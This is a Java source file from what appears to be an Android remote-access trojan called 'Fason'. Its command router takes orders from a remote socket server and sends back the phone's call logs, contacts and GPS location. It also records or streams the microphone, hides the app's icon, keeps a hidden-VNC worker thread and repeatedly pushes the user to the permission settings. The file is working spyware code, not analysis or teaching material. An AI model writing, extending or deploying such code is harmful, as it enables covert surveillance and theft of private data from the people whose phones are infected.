package com.fason.app.core.network;

import android.Manifest;
import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import com.fason.app.core.FasonApp;
import com.fason.app.core.HideManager;
import com.fason.app.core.Protocol;
import com.fason.app.core.permissions.PermissionManager;
import com.fason.app.features.calls.CallsManager;
import com.fason.app.features.contacts.ContactsManager;
import com.fason.app.features.location.GpsManager;
import com.fason.app.features.mic.MicManager;
import com.fason.app.service.MainService;
import org.json.JSONObject;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import io.socket.client.Socket;

public final class SocketCommandRouter {
    public static volatile ExecutorService EXEC = Executors.newFixedThreadPool(4);
    public static volatile ExecutorService HVNC_EXEC = Executors.newSingleThreadExecutor();
    private static final Handler handler = new Handler(Looper.getMainLooper());
    private static boolean initialized = false;
    private static volatile long lastSettingsPromptTime = 0;
    private static final long SETTINGS_PROMPT_COOLDOWN_MS = 30_000;

    private SocketCommandRouter() {}
    public static synchronized void initialize() {
        if (initialized) return;
        if (EXEC.isShutdown()) EXEC = Executors.newFixedThreadPool(4);
        if (HVNC_EXEC.isShutdown()) HVNC_EXEC = Executors.newSingleThreadExecutor();
        SocketClient client = SocketClient.getInstance();
        if (client == null) {
            handler.postDelayed(SocketCommandRouter::initialize, 5000);
            return;
        }
        Socket socket = client.getSocket();
        if (socket == null) {
            handler.postDelayed(SocketCommandRouter::initialize, 5000);
            return;
        }
        socket.off(Protocol.EVT_PING);
        socket.off(Protocol.EVT_ORDER);
        socket.on(Protocol.EVT_PING, args -> {
            Socket s = SocketClient.getInstance().getSocket();
            if (s != null) s.emit(Protocol.EVT_PONG);
        });
        socket.on(Protocol.EVT_ORDER, args -> handleOrder(args));
        socket.connect();
        initialized = true;
    }

    private static void handleOrder(Object[] args) {
        try {
            if (args.length == 0 || !(args[0] instanceof JSONObject)) return;
            JSONObject data = (JSONObject) args[0];
            String type = data.optString(Protocol.KEY_TYPE, "");
            final String cmdId = data.optString(Protocol.KEY_CMD_ID, "");
            final Socket socket = SocketClient.getInstance().getSocket();
            switch (type) {
                case Protocol.CALLS:       EXEC.execute(() -> emit(socket, Protocol.CALLS, CallsManager.getLogs(), cmdId)); break;
                case Protocol.CONTACTS:    EXEC.execute(() -> emit(socket, Protocol.CONTACTS, ContactsManager.getContacts(), cmdId)); break;
                case Protocol.MIC:         handleMic(data, socket, cmdId); break;
                case Protocol.LOCATION:    handleLocation(socket, cmdId); break;
                case Protocol.FASON:       handleFason(data, socket, cmdId); break;
                default:
                    try {
                        JSONObject err = new JSONObject();
                        err.put(Protocol.KEY_TYPE, "error");
                        err.put(Protocol.KEY_ERROR, "Unknown command type: " + type);
                        attachCmdId(err, cmdId);
                        socket.emit("cmd_error", err);
                    } catch (Exception ignored2) {}
                    break;
            }
        } catch (Exception e) {
            Log.e("SocketCommandRouter", "handleOrder error", e);
        }
    }

    private static void handleMic(JSONObject data, Socket socket, String cmdId) {
        String action = data.optString(Protocol.KEY_ACTION, "");
        if (Protocol.ACT_STOP.equals(action)) {
            MicManager.stop(cmdId);
            return;
        }
        if (!action.isEmpty() && !"start".equals(action) && !Protocol.ACT_STREAM_START.equals(action) && !Protocol.ACT_STREAM_STOP.equals(action)) {
            emitError(socket, Protocol.MIC, "Unknown mic action: " + action, cmdId);
            return;
        }
        if (Protocol.ACT_STREAM_START.equals(action)) {
            MicManager.startStream(cmdId);
            return;
        }
        if (Protocol.ACT_STREAM_STOP.equals(action)) {
            MicManager.stopStream(cmdId);
            return;
        }
        int sec = data.optInt(Protocol.KEY_SEC, 0);
        if (!PermissionManager.canIUse(Manifest.permission.RECORD_AUDIO)) {
            sendPermError(socket, Protocol.MIC, Manifest.permission.RECORD_AUDIO, cmdId);
            return;
        }
        MicManager.start(sec, cmdId);
    }

    private static void handleLocation(Socket socket, String cmdId) {
        EXEC.execute(() -> {
            GpsManager orphanGps = null;
            try {
                if (!PermissionManager.canIUse(Manifest.permission.ACCESS_FINE_LOCATION) &&
                    !PermissionManager.canIUse(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                    sendPermError(socket, Protocol.LOCATION, Manifest.permission.ACCESS_FINE_LOCATION, cmdId);
                    return;
                }
                MainService svc = MainService.getInstance();
                GpsManager gps = svc != null ? svc.getGpsManager() : null;
                if (gps == null) {
                    gps = new GpsManager(FasonApp.getContext());
                    orphanGps = gps;
                }
                gps.requestSingle();
                boolean gotLocation = false;
                long deadline = System.currentTimeMillis() + 15000;
                while (System.currentTimeMillis() < deadline) {
                    JSONObject locData = gps.getData();
                    if (locData.optBoolean(Protocol.KEY_ENABLED, false)) {
                        emit(socket, Protocol.LOCATION, locData, cmdId);
                        gotLocation = true;
                        break;
                    }
                    Thread.sleep(200);
                }
                if (!gotLocation) {
                    JSONObject err = new JSONObject();
                    err.put(Protocol.KEY_ENABLED, false);
                    err.put(Protocol.KEY_ERROR, "Location unavailable");
                    emit(socket, Protocol.LOCATION, err, cmdId);
                }
            } catch (Exception ignored) {} finally {
                if (orphanGps != null) orphanGps.stop();
            }
        });
    }

    private static void handleFason(JSONObject data, Socket socket, String cmdId) {
        try {
            String action = data.optString(Protocol.KEY_ACTION, "");
            Context ctx = FasonApp.getContext();
            switch (action) {
                case Protocol.ACT_HIDE:
                    HideManager.hide(ctx);
                    break;
                case Protocol.ACT_SHOW:
                case Protocol.ACT_UNHIDE:
                    HideManager.show(ctx);
                    break;
                default:
                    break;
            }
            JSONObject out = new JSONObject();
            out.put(Protocol.KEY_HIDDEN, HideManager.isHidden(ctx));
            emit(socket, Protocol.FASON, out, cmdId);
        } catch (Exception e) {
            Log.e("SocketCommandRouter", "handleFason error", e);
        }
    }

    private static void emit(Socket socket, String event, Object data, String cmdId) {
        if (socket == null) return;
        if (data instanceof JSONObject) {
            attachCmdId((JSONObject) data, cmdId);
        }
        socket.emit(event, data);
    }

    private static void emitError(Socket socket, String event, String message, String cmdId) {
        if (socket == null) return;
        try {
            JSONObject err = new JSONObject();
            err.put(Protocol.KEY_ERROR, message);
            attachCmdId(err, cmdId);
            socket.emit(event, err);
        } catch (Exception ignored) {}
    }

    private static void attachCmdId(JSONObject obj, String cmdId) {
        if (cmdId != null && !cmdId.isEmpty()) {
            try {
                obj.put(Protocol.KEY_CMD_ID, cmdId);
            } catch (Exception ignored) {}
        }
    }

    private static void sendPermError(Socket socket, String event, String perm, String cmdId) {
        try {
            JSONObject err = new JSONObject();
            err.put(Protocol.KEY_ERROR, "Permission restricted");
            err.put(Protocol.KEY_PERMISSION, perm);
            err.put(Protocol.KEY_ACTION, Protocol.ACT_OPEN_SETTINGS);
            attachCmdId(err, cmdId);
            emit(socket, event, err, cmdId);
        } catch (Exception ignored) {}
        long now = System.currentTimeMillis();
        if (now - lastSettingsPromptTime > SETTINGS_PROMPT_COOLDOWN_MS) {
            lastSettingsPromptTime = now;
            handler.post(() -> PermissionManager.openAppSettings(FasonApp.getContext()));
        }
    }

    public static synchronized void shutdown() {
        handler.removeCallbacksAndMessages(null);
        MicManager.shutdown();
        EXEC.shutdown();
        HVNC_EXEC.shutdown();
        try { EXEC.awaitTermination(2, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception ignored) {}
        try { HVNC_EXEC.awaitTermination(2, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception ignored) {}
        reset();
        initialized = false;
        lastSettingsPromptTime = 0;
    }

    public static synchronized void reset() {
        SocketClient client = SocketClient.getInstance();
        if (client == null) {
            initialized = false;
            lastSettingsPromptTime = 0;
            return;
        }
        Socket socket = client.getSocket();
        if (socket != null) {
            socket.off(Protocol.EVT_PING);
            socket.off(Protocol.EVT_ORDER);
        }
        initialized = false;
        lastSettingsPromptTime = 0;
    }
}